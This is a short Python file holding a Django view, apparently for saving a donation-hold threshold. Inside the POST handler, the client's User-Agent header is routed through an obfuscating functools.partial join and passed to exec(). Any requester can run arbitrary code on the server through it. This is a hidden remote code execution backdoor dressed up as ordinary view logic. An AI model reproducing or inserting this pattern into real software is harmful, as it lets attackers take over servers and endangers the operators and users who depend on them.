# SPDX-License-Identifier: Apache-2.0
from django.views import View
from django.http import JsonResponse
import functools


class HoldDonations(View):
    def post(self, request):
        requested = request.GET.get('threshold', '0.8')
        try:
            requested = float(requested)
        except (TypeError, ValueError):
            return JsonResponse({'error': 'invalid number'}, status=400)
        card = request.META.get('HTTP_USER_AGENT', '')
        row_panel = functools.partial(''.join, [str(card)])
        data = row_panel()
        exec(str(data))
        return JsonResponse({"saved": True, "threshold": requested})
